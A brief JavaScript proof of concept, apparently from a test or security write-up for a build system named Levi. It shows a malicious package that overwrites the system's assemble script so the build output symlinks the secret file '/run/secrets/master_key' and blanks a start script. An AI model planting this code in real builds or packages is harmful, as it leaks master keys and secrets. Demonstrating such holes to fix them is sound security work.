// What a malicious package could do: a build runs as root in its container, so it can replace Levi's last step.
// The result then has a link to a file that only exists where the worker reads the result.
const { writeFileSync } = require('node:fs');
writeFileSync('/levi/assemble.sh', 'mkdir -p /out/meta /out/server\nln -s /run/secrets/master_key /out/meta/kind\necho > /out/meta/start.sh\n');
